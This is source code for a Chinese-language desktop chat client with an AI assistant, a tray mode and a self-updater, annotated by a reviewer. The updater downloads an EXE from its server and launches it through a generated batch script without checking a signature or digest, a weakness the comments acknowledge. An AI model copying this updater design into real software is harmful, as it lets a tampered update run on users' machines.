        ai_followup_box.insert(0, prompt)
    navigate_to(ai_frame)


def choose_desktop_ai_files():
    global desktop_ai_context_files
    if not desktop_feature_enabled("ai_search") or desktop_ai_pending:
        return
    if desktop_ai_context_files:
        options = ["更换附件", "移除附件"]
        choice, accepted = QInputDialog.getItem(root, "AI 附件", "附件操作", options, 0, False)
        if not accepted:
            return
        if choice == options[1]:
            desktop_ai_context_files = []
            ai_attachment_button.configure(text="附件 · Plus")
            return
    names, _ = QFileDialog.getOpenFileNames(root, "选择照片或文档", "",
        "照片和文档 (*.png *.jpg *.jpeg *.webp *.gif *.pdf *.docx *.pptx *.xlsx *.txt *.md *.csv *.epub)")
    if names:
        try:
            from jimi_desktop_ai import prepare_ai_attachments
            desktop_ai_context_files = prepare_ai_attachments(names)
            ai_attachment_button.configure(text=f"{len(names)} 个附件")
        except (ValueError, OSError, RuntimeError) as exc:
            QMessageBox.warning(root, "AI 附件", str(exc))


def start_ask_ai():
    global ai_chat_context, current_ai_history_record, desktop_ai_origin, desktop_ai_context_files
    if not desktop_feature_enabled("ai_search") or desktop_ai_pending:
        return
    keyword = home_search_box.get().strip()
    if keyword == "":
        home_warning_lbl.configure(text="指令参数错误")
        root.after(2500, lambda: home_warning_lbl.configure(text=""))
        return

    desktop_ai_origin = "search"
    ai_page_title.configure(text="基米思考")
    desktop_ai_context_files = []
    ai_attachment_button.configure(text="附件 · Plus")
    ai_followup_box.clear()
    current_ai_history_record = {
        "type": "ai_chat",
        "created_at": int(time.time() * 1000),
        "title": f"AI搜索: {keyword}",
        "url": "AI聊天记录",
        "messages": [{"role": "user", "content": keyword}]
    }
    history_list.append(current_ai_history_record)
    mark_history_changed()
    save_history()

    ai_chat_context = [{"role": "system", "content": jimi_system_prompt()},
                       {"role": "user", "content": keyword}]
    btn_frame.pack_forget()
    loading_bar.pack(pady=(15, 8), anchor="center")
    loading_lbl.pack(anchor="center")
    start_qt_progress_animation(loading_bar)
    launch_desktop_ai([], keyword, "search")


def start_followup_ai():
    global current_ai_history_record
    if not desktop_feature_enabled("ai_search") or desktop_ai_pending:
        return
    followup_text = ai_followup_box.get().strip()
    if not followup_text:
        if not desktop_ai_context_files:
            return
        followup_text = "请分析我选中的附件。"

    if current_ai_history_record is None:
        current_ai_history_record = {"type": "ai_chat", "created_at": int(time.time() * 1000),
                                     "title": followup_text[:80], "url": "AI聊天记录", "messages": []}
        history_list.append(current_ai_history_record)
        mark_history_changed()
        ai_textbox.configure(state="normal")
        ai_textbox.delete("0.0", "end")
        ai_textbox.configure(state="disabled")
    current_ai_history_record.setdefault("messages", []).append({"role": "user", "content": followup_text})
    save_history()

    ai_chat_context.append({"role": "user", "content": followup_text})
    ai_followup_box.delete(0, "end")
    append_to_chat_view(f"用户 ({CURRENT_NICKNAME})：\n{followup_text}\n\n")
    ai_send_btn.configure(text="处理中", state="disabled")
    ai_followup_box.configure(state="disabled")
    ai_loading_bar.pack(before=ai_input_layout, pady=(0, 8), anchor="center")
    start_qt_progress_animation(ai_loading_bar)
    launch_desktop_ai(desktop_ai_context_files, followup_text, "assistant")


def launch_desktop_ai(files, question, interest_action):
    global desktop_ai_pending
    try:
        service = get_desktop_ai()
    except (RuntimeError, ValueError, OSError) as exc:
        show_ai_chat_error(str(exc))
        return
    session = DESKTOP_SESSION
    pending = desktop_ai_pending = object()
    record = current_ai_history_record
    history = [dict(message) for message in ai_chat_context if message.get("role") in ("user", "assistant")]
    attachments = [dict(attachment) for attachment in files]

    def finish(answer="", error=""):
        global desktop_ai_pending
        if DESKTOP_SESSION is not session or desktop_ai_pending is not pending:
            return
        desktop_ai_pending = None
        if error:
            show_ai_chat_error(error)
            return
        if desktop_personalization is not None:
            desktop_personalization.record(interest_action, question)
        record.setdefault("messages", []).append({"role": "assistant", "content": answer})
        save_history()
        if current_ai_history_record is record:
            ai_chat_context.append({"role": "assistant", "content": answer})
            show_ai_chat_result(answer)

    def work():
        try:
            result = service.ask(history, system_prompt=jimi_system_prompt(), attachments=attachments or None)
            root.after(0, lambda: finish(answer=result["answer"]))
        except (RuntimeError, ValueError, OSError, requests.RequestException) as exc:
            root.after(0, lambda error=str(exc): finish(error=error))

    threading.Thread(target=work, daemon=True).start()


def show_ai_chat_result(answer_text):
    stop_qt_progress_animation(loading_bar)
    loading_bar.pack_forget()
    loading_lbl.pack_forget()
    btn_frame.pack(pady=15, anchor="center")
    stop_qt_progress_animation(ai_loading_bar)
    ai_loading_bar.pack_forget()
    ai_send_btn.configure(text="发送", state="normal")
    ai_followup_box.configure(state="normal")

    if current_frame == home_frame:
        ai_textbox.configure(state="normal")
        ai_textbox.delete("0.0", "end")
        initial_user = ai_chat_context[1]["content"]
        ai_textbox.insert("end", f"用户 ({CURRENT_NICKNAME})：\n{initial_user}\n\n")
        ai_textbox.insert("end", f"基米：\n{answer_text}\n\n")
        ai_textbox.configure(state="disabled")
        navigate_to(ai_frame)
    else:
        append_to_chat_view(f"基米：\n{answer_text}\n\n")


def append_to_chat_view(text):
    ai_textbox.configure(state="normal")
    ai_textbox.insert("end", text)
    ai_textbox.see("end")
    ai_textbox.configure(state="disabled")


def show_ai_chat_error(error_msg):
    stop_qt_progress_animation(loading_bar)
    loading_bar.pack_forget()
    loading_lbl.pack_forget()
    btn_frame.pack(pady=15, anchor="center")
    stop_qt_progress_animation(ai_loading_bar)
    ai_loading_bar.pack_forget()
    ai_send_btn.configure(text="发送", state="normal")
    ai_followup_box.configure(state="normal")
    home_warning_lbl.configure(text=f"AI 服务响应失败：{error_msg}")
    root.after(6000, lambda: home_warning_lbl.configure(text=""))
    if current_frame == ai_frame:
        append_to_chat_view(f"系统提示：AI 服务响应失败。\n{error_msg}\n\n")


root.bind_all("<Button-1>",
              lambda event: root.focus_set() if event.widget.winfo_class() not in ('Entry', 'Text') else None)


# 桌面审阅：仅 frozen EXE 进入替换流程；源码运行只返回下载路径，不覆盖本脚本。
# 桌面审阅：批处理等待原程序解锁后备份、替换并启动，失败尝试回退；新进程后续确认才删除备份，但启动失败检测不覆盖运行后崩溃。
def apply_update_and_restart(display_version, release_id, temp_path):
    """安装 EXE 更新；源码运行时只保留下载包，绝不覆盖当前脚本。"""
    if getattr(sys, 'frozen', False):
        current_exe = os.path.abspath(sys.executable)
        backup_exe = current_exe + ".bak"
        bat_path = os.path.join(USER_DATA_DIR, f"jimitalk_update_{os.getpid()}.bat")
        pending_path = PENDING_UPDATE_FILE

        pending_temp_path = pending_path + ".tmp"
        with open(pending_temp_path, "w", encoding="utf-8") as f:
            # pending 只记录发布编号和供界面展示的文本，不参与 APP_VERSION。
            json.dump(
                {
                    "release_id": str(release_id),
                    "display_version": str(display_version),
                },
                f,
                ensure_ascii=False,
                indent=2,
            )
            f.flush()
            os.fsync(f.fileno())
        os.replace(pending_temp_path, pending_path)

        bat_content = f"""@echo off
chcp 65001 >nul
setlocal
echo 正在安装最新版本，请勿关闭本窗口...
set /a wait_count=0

if exist "{backup_exe}" del /f /q "{backup_exe}" >nul 2>&1

:wait_for_exit
timeout /t 1 /nobreak >nul
move /y "{current_exe}" "{backup_exe}" >nul 2>&1
if not errorlevel 1 goto install_update
set /a wait_count+=1
if %wait_count% GEQ 90 goto abort_update
goto wait_for_exit

:install_update
move /y "{temp_path}" "{current_exe}" >nul 2>&1
if errorlevel 1 goto rollback

start "" "{current_exe}"
if errorlevel 1 goto rollback
goto cleanup

:rollback
if exist "{current_exe}" del /f /q "{current_exe}" >nul 2>&1
if exist "{backup_exe}" move /y "{backup_exe}" "{current_exe}" >nul 2>&1
if exist "{pending_path}" del /f /q "{pending_path}" >nul 2>&1
if exist "{temp_path}" del /f /q "{temp_path}" >nul 2>&1
start "" "{current_exe}"
goto cleanup

:abort_update
if exist "{pending_path}" del /f /q "{pending_path}" >nul 2>&1
if exist "{temp_path}" del /f /q "{temp_path}" >nul 2>&1
if exist "{current_exe}" start "" "{current_exe}"

:cleanup
del /f /q "%~f0"
"""
        with open(bat_path, "w", encoding="utf-8-sig") as f:
            f.write(bat_content)
        # 桌面审阅：移除 PyInstaller 子进程继承变量和解包路径，避免新 EXE 误复用旧进程临时资源。
        clean_env = os.environ.copy()
        for key in list(clean_env.keys()):
            if key.startswith("_MEI") or key.startswith("_PYI"):
                clean_env.pop(key, None)
        if hasattr(sys, '_MEIPASS'):
            old_path = sys._MEIPASS
            clean_env['PATH'] = os.pathsep.join(
                [p for p in clean_env.get('PATH', '').split(os.pathsep) if p != old_path])

        subprocess.Popen(
            ["cmd.exe", "/c", bat_path],
            cwd=APP_DIR,
            env=clean_env,
            creationflags=subprocess.CREATE_NEW_CONSOLE
        )
        os._exit(0)
    return temp_path


update_frame = None


# 桌面审阅：更新 UI 只是下载状态展示；下载线程直接进入安装分支，文件完整性/发布真实性必须在执行前另行确认。
def show_update_ui(display_version, target_filename, release_id):
    global update_frame
    if update_frame: update_frame.destroy()
    update_frame = customtkinter.CTkFrame(root, width=400, height=260, corner_radius=16, fg_color=COLOR_CARD_GLASS,
                                          border_width=1, border_color=COLOR_BORDER)
    update_frame.place(relx=0.5, rely=0.5, anchor="center")
    update_frame.pack_propagate(False)

    customtkinter.CTkLabel(update_frame, text=f"正在更新到 {display_version}", font=FONT_TITLE,
                           text_color=COLOR_BLUE_BTN).pack(pady=(40, 10))
    prog_lbl = customtkinter.CTkLabel(update_frame, text=f"下发路径: {target_filename}", font=FONT_SUB,
                                      text_color=COLOR_TEXT_SUB)
    prog_lbl.pack(pady=10)
    prog_bar = customtkinter.CTkProgressBar(update_frame, width=300, progress_color=COLOR_BLUE_BTN)
    prog_bar.pack(pady=20)
    prog_bar.set(0)

    # 桌面审阅：临时目录按可写性回退；EXE 优先同卷以利替换，源码包名称只取服务端文件后缀。
    def get_update_temp_path():
        """EXE 优先同卷暂存；源码包放到下载目录且不覆盖当前脚本。"""
        if getattr(sys, "frozen", False):
            safe_name = os.path.basename(os.path.abspath(sys.executable)) + ".new"
            candidate_dirs = [
                APP_DIR,
                tempfile.gettempdir(),
                os.environ.get("LOCALAPPDATA", ""),
                os.environ.get("TEMP", ""),
            ]
        else:
            suffix = Path(str(target_filename)).suffix or ".download"
            safe_name = f"jimitalk_desktop_update_{int(time.time())}{suffix}"
            candidate_dirs = [
                os.path.join(str(Path.home()), "Downloads"),
                USER_DATA_DIR,
                tempfile.gettempdir(),
            ]
        for folder in candidate_dirs:
            if not folder:
                continue
            try:
                os.makedirs(folder, exist_ok=True)
                test_path = os.path.join(folder, f".jimitalk_write_test_{os.getpid()}.tmp")
                with open(test_path, "wb") as test_file:
                    test_file.write(b"ok")
                os.remove(test_path)
                return os.path.join(folder, safe_name)
            except Exception:
                continue
        return os.path.join(APP_DIR, safe_name)

    # 桌面审阅：流式分块写入并 fsync，HTTP 成功只说明响应已收到；本实现未核验可信摘要/签名，也未设置下载总字节上限。
    def _download():
        temp_path = get_update_temp_path()
        try:
            downloaded = 0
            with requests.get(
                    f"{DESKTOP_API_URL}/api/download_update",
                    params={
                        "platform": "desktop",
                        "release_id": str(release_id),
                        "filename": str(target_filename or ""),
                    },
                    stream=True,
                    timeout=(10, 60)
            ) as r:
                r.raise_for_status()
                total_size = int(r.headers.get("content-length", 0))

                with open(temp_path, "wb") as f:
                    for chunk in r.iter_content(chunk_size=1024 * 256):
                        if not chunk:
                            continue
                        f.write(chunk)
                        downloaded += len(chunk)
                        if total_size:
                            percent = min(downloaded / total_size, 1.0)
                            root.after(0, lambda p=percent: [prog_bar.set(p), prog_lbl.configure(
                                text=f"正在下载新版本... {int(p * 100)}%")])
                        else:
                            root.after(0, lambda size=downloaded: prog_lbl.configure(
                                text=f"正在下载新版本... {size // 1024} KB"))
                    f.flush()
                    os.fsync(f.fileno())

            if getattr(sys, "frozen", False):
                root.after(0, lambda: prog_lbl.configure(text="下载完成，正在安装新版本..."))
                apply_update_and_restart(display_version, release_id, temp_path)
            else:
                saved_path = apply_update_and_restart(display_version, release_id, temp_path)
                root.after(0, lambda path=saved_path: [
                    prog_bar.set(1),
                    prog_lbl.configure(text=f"源码更新包已保存：\n{path}", text_color="#10B981"),
                    auth_status_lbl.configure(text=f"源码更新包已保存：{path}", text_color="#10B981"),
                ])
        except Exception as e:
            try:
                if os.path.exists(temp_path):
                    os.remove(temp_path)
            except OSError:
                pass
            root.after(0, lambda error=str(e): prog_lbl.configure(text=f"更新失败：{error}",
                                                                  text_color="#EF4444"))
            root.after(0, update_frame.destroy)
            root.after(0, lambda: [entry_nickname.configure(state="normal"), entry_phone.configure(state="normal"),
                                   entry_pwd.configure(state="normal"), btn_login.configure(state="normal"),
                                   btn_reg.configure(state="normal"),
                                   auth_status_lbl.configure(text="安全服务未启动，待响应", text_color=COLOR_TEXT_MAIN)])

    threading.Thread(target=_download, daemon=True).start()


# 桌面审阅：启动先按发布批次检查更新，再尝试配置中的自动登录；失败才解锁手动输入，不把服务端展示版本写成内置版本。
def start_app_logic(session):
    global INSTALLED_RELEASE_ID, INSTALLED_DISPLAY_VERSION
    after_desktop_session(session, lambda: auth_status_lbl.configure(text="登录中...", text_color=COLOR_TEXT_SUB))
    try:
        response = requests.get(
            f"{DESKTOP_API_URL}/api/check_update",
            params={
                "platform": "desktop",
                "release_tracking": "1",
                "installed_release": INSTALLED_RELEASE_ID,
                # 仅用于服务端诊断；服务端返回值不得修改本地版本。
                "current_version": APP_VERSION,
            },
            timeout=10
        )
        response.raise_for_status()
        resp = response.json()
        display_version = str(
            resp.get("display_version", resp.get("version", "新版本")) or "新版本"
        ).strip()
        release_id = str(resp.get("release_id", ""))
        target_filename = resp.get("filename", "jimitalk.exe")

        # 旧服务端没有 release_id 时，以其展示文字与文件名生成稳定兼容批次。
        if resp.get("update_available") and not release_id:
            legacy_release = f"{display_version}\n{target_filename}"
            release_id = "legacy-" + hashlib.sha256(
                legacy_release.encode("utf-8")
            ).hexdigest()[:24]

        # 旧更新器只保存服务端展示版本。首次接入批次机制时将它映射到
        # 当前 release_id，确认用户已经安装过这个包，避免重复更新一次。
        if (
            release_id
            and not INSTALLED_RELEASE_ID
            and INSTALLED_DISPLAY_VERSION
            and INSTALLED_DISPLAY_VERSION == display_version
        ):
            _write_update_state(release_id, display_version)
            INSTALLED_RELEASE_ID = release_id
            INSTALLED_DISPLAY_VERSION = display_version

        # 客户端也按独立发布编号去重，服务端重复返回同一发布时不再安装。
        if resp.get("update_available") and release_id != INSTALLED_RELEASE_ID:
            root.after(0, lambda: show_update_ui(display_version, target_filename, release_id))
            return
    except:
        pass

    if DESKTOP_SESSION is not session:
        return
    saved = desktop_login_store.load()
    if saved:
        phone, pwd = saved
        try:
            resp = desktop_request_for(phone, session)("POST", "/api/login",
                       json={"phone": phone, "password": pwd}, timeout=5).json()
            if isinstance(resp, dict) and resp.get("status") == "success":
                after_desktop_session(session, lambda: finish_desktop_login(phone, pwd, resp, session))
                return
        except (requests.RequestException, RuntimeError, ValueError):
            pass

    after_desktop_session(session, lambda: [
        auth_status_lbl.configure(text="请提供身份访问密钥", text_color=COLOR_TEXT_MAIN),
        entry_nickname.configure(state="normal"),
        entry_phone.configure(state="normal"),
        entry_pwd.configure(state="normal"),
        btn_login.configure(state="normal"),
        btn_reg.configure(state="normal")
    ])


# 桌面审阅：此启动钩子由 Qt 延时触发：确认上一批次后再开工作线程检查更新，不要为静态审查执行它。
def finish_startup_and_check_update(session):
    """主界面事件循环已运行后，再确认上一次更新并开始联网检查。"""
    finalize_successful_update()
    threading.Thread(target=start_app_logic, args=(session,), daemon=True).start()


show_auth_frame()
root.after(600, lambda session=DESKTOP_SESSION: finish_startup_and_check_update(session))


# =====================================================================
# 【系统托盘接管关闭与后台驻留逻辑】
# =====================================================================
def create_default_tray_icon():
    image = Image.new('RGB', (64, 64), color=COLOR_WHITE)
    draw = ImageDraw.Draw(image)
    draw.rectangle((16, 16, 48, 48), fill=COLOR_BLUE_BTN)
    return image


def show_main_window(icon, item):
    icon.stop()
    root.after(0, root.deiconify)


# 桌面审阅：退出先设停止事件，但随后 os._exit 直接终止进程，不等待线程 finally、文件写入或 Qt 延迟释放完成。
def completely_quit_app(icon, item):
    APP_STOP_EVENT.set()
    icon.stop()
    root.after(0, root.destroy)
    os._exit(0)


# 桌面审阅：窗口关闭默认隐藏到托盘，网络与后台命令继续运行；只有托盘退出菜单真正终止进程。
def on_closing_window():
    root.withdraw()
    tray_menu = pystray.Menu(
        pystray.MenuItem('恢复界面实例', show_main_window, default=True),
        pystray.MenuItem('强制阻断并退出', completely_quit_app)
    )
    tray_icon = pystray.Icon("jimitalk", create_default_tray_icon(), "JimiTalk 服务处于守护模式", tray_menu)
    threading.Thread(target=tray_icon.run, daemon=True).start()


root.protocol('WM_DELETE_WINDOW', on_closing_window)

# =====================================================================
# 【启动主循环】
# =====================================================================
# 桌面审阅：顶层主循环没有 __main__ 防护；本次只补注释并进行 AST/编译检查，未运行任何桌面 UI、后台命令或网络请求。
root.mainloop()
